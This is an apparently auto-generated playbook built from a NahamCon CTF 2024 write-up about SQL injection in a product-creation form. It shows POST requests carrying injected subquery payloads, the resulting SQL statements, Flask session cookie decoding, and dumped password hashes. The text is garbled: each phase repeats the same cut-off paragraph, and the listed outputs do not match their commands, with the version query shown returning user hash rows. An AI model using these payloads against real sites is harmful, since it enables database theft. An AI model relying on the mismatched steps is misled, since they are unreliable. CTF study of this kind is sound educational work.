# Hacker Web Store

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6FE6EB52491346EA`
> Repository: siunam321/CTF-Writeups
> Original path: NahamCon-CTF-2024/Web/Hacker-Web-Store/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-CTF-2024/Web/Hacker-Web-Store/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** NahamCon CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam Contributor: @colonneil, @jose.fk 254 solves / 183 points Author: @Jstith Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam Contributor: @colonneil, @jose.fk 254 solves / 183 points Author: @Jstith Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Hacker Web Store and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Index page: In here, we can view some products' details, such as the product name, price, and description. Create page: In here, looks like we can add a new product. Let's try to add a random product: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /create/ with parameter name, price, and desc. After that, our new product will be added to the server's database. Also, did you noticed that the response set a new session cookie for us? As you can see in th

Documented artifact:
POST /create/ HTTP/1.1
Host: challenge.nahamcon.com:31903

name=Your+Mum'&price=69&desc=foobar

**Expected:** [...]
Server: Werkzeug/3.0.1 Python/3.8.10
[...]
Set-Cookie: session=.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as;
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:12(HKT)]
└> flask-unsign --decode --cookie '.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as'
{'_flashes': [('message', 'Success! Added new product to database.')], '_fresh': False, 'db_path': '/home/ctf/session_databases/c9d2627df4b8_db.sqlite', 'token': 'c9d2627df4b8'}
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:14(HKT)]
└> flask-unsign --decode --cookie '.eJxljk9Lw0AQxb_KMJe0sBgoEk168pCD4D9MFcSWMMlOTDDZrTsTUEq_u5ub4GV-PHhv3jth3Y0kPQsW7ycEjcCJReiD0WAZgg8wOKiUlCd2WsDtQ1U-7yJ2j_AUvJ1bFVg5mtjAMQxthGVp1_B6c_dSVrBK3vwc4H6eksRAkuXL7bxvKCTrLR7O5n-vYwqwxyzfYwHy45S-gZct0X4wcXNg6bHoaBQ2

### enumeration: Enumeration (command 2)

Index page: In here, we can view some products' details, such as the product name, price, and description. Create page: In here, looks like we can add a new product. Let's try to add a random product: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /create/ with parameter name, price, and desc. After that, our new product will be added to the server's database. Also, did you noticed that the response set a new session cookie for us? As you can see in th

Documented artifact:
INSERT INTO Products (name, price, desc) VALUES ('Your Mum'', '69', 'foobar');

**Expected:** [...]
Server: Werkzeug/3.0.1 Python/3.8.10
[...]
Set-Cookie: session=.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as;
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:12(HKT)]
└> flask-unsign --decode --cookie '.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as'
{'_flashes': [('message', 'Success! Added new product to database.')], '_fresh': False, 'db_path': '/home/ctf/session_databases/c9d2627df4b8_db.sqlite', 'token': 'c9d2627df4b8'}
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:14(HKT)]
└> flask-unsign --decode --cookie '.eJxljk9Lw0AQxb_KMJe0sBgoEk168pCD4D9MFcSWMMlOTDDZrTsTUEq_u5ub4GV-PHhv3jth3Y0kPQsW7ycEjcCJReiD0WAZgg8wOKiUlCd2WsDtQ1U-7yJ2j_AUvJ1bFVg5mtjAMQxthGVp1_B6c_dSVrBK3vwc4H6eksRAkuXL7bxvKCTrLR7O5n-vYwqwxyzfYwHy45S-gZct0X4wcXNg6bHoaBQ2

### enumeration: Enumeration (command 3)

Index page: In here, we can view some products' details, such as the product name, price, and description. Create page: In here, looks like we can add a new product. Let's try to add a random product: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /create/ with parameter name, price, and desc. After that, our new product will be added to the server's database. Also, did you noticed that the response set a new session cookie for us? As you can see in th

Documented artifact:
POST /create/ HTTP/1.1
Host: challenge.nahamcon.com:31903

name=Your+Mum&price=69&desc=foobar');--+-

**Expected:** [...]
Server: Werkzeug/3.0.1 Python/3.8.10
[...]
Set-Cookie: session=.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as;
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:12(HKT)]
└> flask-unsign --decode --cookie '.eJxNjc0KgzAQhF8l3bMYkNIfb32GHkXCJrupUjXWXelBfPemh0JPwwfzzWzg4oDSsUDdbGA0B4wsgg-GAu5rCBkO5kbEZCZ-m3lJtAY1mgyhokfhEtq9LfLSwtJBHXEQLoC8m1Ezg-3SyDZotJLH-jS5nyk2XKk6VWeKR39x5Et5Db1-rzU9ecryfwH2D7irOys.ZlQPJA.qKfIIh7pJagV3sdMxgX1pVR2_as'
{'_flashes': [('message', 'Success! Added new product to database.')], '_fresh': False, 'db_path': '/home/ctf/session_databases/c9d2627df4b8_db.sqlite', 'token': 'c9d2627df4b8'}
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Web/Hacker-Web-Store)-[2024.05.27|12:58:14(HKT)]
└> flask-unsign --decode --cookie '.eJxljk9Lw0AQxb_KMJe0sBgoEk168pCD4D9MFcSWMMlOTDDZrTsTUEq_u5ub4GV-PHhv3jth3Y0kPQsW7ycEjcCJReiD0WAZgg8wOKiUlCd2WsDtQ1U-7yJ2j_AUvJ1bFVg5mtjAMQxthGVp1_B6c_dSVrBK3vwc4H6eksRAkuXL7bxvKCTrLR7O5n-vYwqwxyzfYwHy45S-gZct0X4wcXNg6bHoaBQ2

### exploitation: Exploitation

Armed with above information, we can try to exploit the SQL injection vulnerability to exfiltrate the database's records! To do so, we can use subquery! A subquery is a SQL query nested inside a larger query. - https://www.w3resource.com/sqlite/sqlite-subqueries.php Payload: Final executed SQL statement: In here, we use the || to concatenate an empty string with the value of the subquery, which is the SQLite version. Nice! It worked! The server uses SQLite version 3.31.1! Now, let's enumerate th

Documented artifact:
POST /create/ HTTP/1.1
Host: challenge.nahamcon.com:31903

name=Your+Mum&price=69&desc='||(SELECT+sqlite_version()));--+-

**Expected:** Joram|pbkdf2:sha256:600000$m28HtZYwJYMjkgJ5$2d481c9f3fe597590e4c4192f762288bf317e834030ae1e069059015fb336c34
James|pbkdf2:sha256:600000$GnEu1p62RUvMeuzN$262ba711033eb05835efc5a8de02f414e180b5ce0a426659d9b6f9f33bc5ec2b
website_admin_account|pbkdf2:sha256:600000$MSok34zBufo9d1tc$b2adfafaeed459f903401ec1656f9da36f4b4c08a50427ec7841570513bf8e57

### exploitation: Exploitation (command 2)

Armed with above information, we can try to exploit the SQL injection vulnerability to exfiltrate the database's records! To do so, we can use subquery! A subquery is a SQL query nested inside a larger query. - https://www.w3resource.com/sqlite/sqlite-subqueries.php Payload: Final executed SQL statement: In here, we use the || to concatenate an empty string with the value of the subquery, which is the SQLite version. Nice! It worked! The server uses SQLite version 3.31.1! Now, let's enumerate th

Documented artifact:
INSERT INTO Products (name, price, desc) VALUES ('Your Mum', '69', ''||(SELECT sqlite_version()));-- -');

**Expected:** Joram|pbkdf2:sha256:600000$m28HtZYwJYMjkgJ5$2d481c9f3fe597590e4c4192f762288bf317e834030ae1e069059015fb336c34
James|pbkdf2:sha256:600000$GnEu1p62RUvMeuzN$262ba711033eb05835efc5a8de02f414e180b5ce0a426659d9b6f9f33bc5ec2b
website_admin_account|pbkdf2:sha256:600000$MSok34zBufo9d1tc$b2adfafaeed459f903401ec1656f9da36f4b4c08a50427ec7841570513bf8e57

### exploitation: Exploitation (command 3)

Armed with above information, we can try to exploit the SQL injection vulnerability to exfiltrate the database's records! To do so, we can use subquery! A subquery is a SQL query nested inside a larger query. - https://www.w3resource.com/sqlite/sqlite-subqueries.php Payload: Final executed SQL statement: In here, we use the || to concatenate an empty string with the value of the subquery, which is the SQLite version. Nice! It worked! The server uses SQLite version 3.31.1! Now, let's enumerate th

Documented artifact:
POST /create/ HTTP/1.1
Host: challenge.nahamcon.com:31903

name=Your+Mum&price=69&desc='||(SELECT+sql+FROM+sqlite_master));--+-

**Expected:** Joram|pbkdf2:sha256:600000$m28HtZYwJYMjkgJ5$2d481c9f3fe597590e4c4192f762288bf317e834030ae1e069059015fb336c34
James|pbkdf2:sha256:600000$GnEu1p62RUvMeuzN$262ba711033eb05835efc5a8de02f414e180b5ce0a426659d9b6f9f33bc5ec2b
website_admin_account|pbkdf2:sha256:600000$MSok34zBufo9d1tc$b2adfafaeed459f903401ec1656f9da36f4b4c08a50427ec7841570513bf8e57

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `NahamCon-CTF-2024/Web/Hacker-Web-Store/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-CTF-2024/Web/Hacker-Web-Store/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
